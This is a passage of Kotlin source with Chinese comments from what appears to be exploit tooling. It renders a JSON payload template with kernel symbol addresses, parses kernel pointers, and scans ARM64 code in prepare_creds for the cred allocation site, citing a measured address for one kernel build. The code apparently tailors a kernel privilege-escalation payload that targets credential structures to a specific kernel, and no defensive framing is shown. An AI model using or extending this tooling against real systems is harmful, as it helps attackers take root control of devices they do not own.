    // ---- 模板文本 <-> (key, token) 表 -----------------------------------------------

    private class Entry(val key: String, val token: String, val start: Int, val end: Int)

    private fun unquote(raw: String): String {
        val t = raw.trim()
        if (t.length >= 2 && t[0] == 34.toChar() && t[t.length - 1] == 34.toChar()) {
            return t.substring(1, t.length - 1)
        }
        return t
    }

    /**
     * 扫出模板里所有 `"key": <token>`，token 是带引号的字符串或数字。
     * 手写扫描而不是正则：payload 的 JSON 缩进固定，扫描比一路转义的正则更好读。
     */
    private fun entries(text: String): List<Entry> {
        val list = ArrayList<Entry>()
        var i = 0
        while (i < text.length) {
            val open = text.indexOf(34.toChar(), i)
            if (open < 0) break
            val close = text.indexOf(34.toChar(), open + 1)
            if (close < 0) break
            val key = text.substring(open + 1, close)
            var j = close + 1
            while (j < text.length && text[j].isWhitespace()) j++
            if (j >= text.length || text[j] != 58.toChar()) {
                i = close + 1
                continue
            }
            j++
            while (j < text.length && text[j].isWhitespace()) j++
            val start = j
            var end = -1
            if (j < text.length && text[j] == 34.toChar()) {
                var k = j + 1
                while (k < text.length) {
                    val c = text[k]
                    if (c == 92.toChar()) k += 2
                    else if (c == 34.toChar()) {
                        k++
                        break
                    } else {
                        k++
                    }
                }
                end = k
            } else {
                var k = j
                while (k < text.length && isNumChar(text[k])) k++
                end = k
            }
            if (end > start) {
                list.add(Entry(key, text.substring(start, end), start, end))
                i = end
            } else {
                i = close + 1
            }
        }
        return list
    }

    private fun isNumChar(c: Char): Boolean =
        c.isDigit() || c.code == 45 || c.code == 120 || c.code == 88 ||
            (c.code in 97..102) || (c.code in 65..70)

    /** 只替换 [next] 里给出的键的 token，其余字节（缩进、换行、引号风格）原样保留。 */
    private fun render(template: String, next: Map<String, String>): String {
        if (next.isEmpty()) return template
        val sb = StringBuilder(template.length + 64)
        var cursor = 0
        for (e in entries(template)) {
            val token = next[e.key] ?: continue
            sb.append(template, cursor, e.start)
            sb.append(token)
            cursor = e.end
        }
        sb.append(template, cursor, template.length)
        return sb.toString()
    }

    private fun numOf(token: String): Long? {
        val t = unquote(token)
        if (t.isEmpty()) return null
        val neg = t[0] == 45.toChar()
        val body = if (neg) t.substring(1) else t
        if (body.isEmpty()) return null
        val hex = body.length > 2 && body[0] == 48.toChar() && (body[1] == 120.toChar() || body[1] == 88.toChar())
        // 符号地址是内核态指针（0xffffffc0... ），按有符号 Long 读会溢出，必须用无符号解析。
        val v = try {
            if (hex) {
                val b = body.substring(2)
                try {
                    java.lang.Long.parseLong(b, 16)
                } catch (e2: NumberFormatException) {
                    java.lang.Long.parseUnsignedLong(b, 16)
                }
            } else {
                java.lang.Long.parseLong(body, 10)
            }
        } catch (e: NumberFormatException) {
            return null
        }
        return if (neg) -v else v
    }


    /**
     * `prepare_creds` 里第一条 BL 到 kmem_cache_alloc 家族，它的返回地址就是 cred 分配点，
     * payload 只拿低 21 位做对照（同一 2 MiB 段内地址低 21 位不变）。
     * 实测 g554929766a0d：BL 在 0xffffffc080238454，返回 0xffffffc080238458，低 21 位 = 0x38458。
     */
    private fun credAllocSite(image: ByteArray, base: Long, symbols: Map<String, Long>): Int {
        val fn = symbols["prepare_creds"] ?: symbols["prepare_kernel_cred"] ?: return 0
        val alloc = HashSet<Long>()
        for (n in ALLOC_SYMS) {
            val v = symbols[n] ?: 0L
            if (v != 0L) alloc.add(v)
        }
        if (alloc.isEmpty()) return 0
        val limit = minOf(nextSymbolAfter(symbols, fn), fn + 0x4000)
        var pc = fn
        while (pc + 4 <= limit) {
            val fo = pc - base
            if (fo < 0 || fo + 4 > image.size) return 0
            val w = image.u32le(fo.toInt())
            if ((w and -0x04000000) == -0x6C000000) {
                val off = ((w shl 6) shr 4).toLong()
                if (alloc.contains(pc + off)) return ((pc + 4) and 0x1FFFFF).toInt()
            }
            pc += 4
        }
        return 0
    }

    private fun nextSymbolAfter(symbols: Map<String, Long>, addr: Long): Long {
        var best = Long.MAX_VALUE
        for (v in symbols.values) if (v > addr && v < best) best = v
        return if (best == Long.MAX_VALUE) addr + 0x4000 else best
    }
}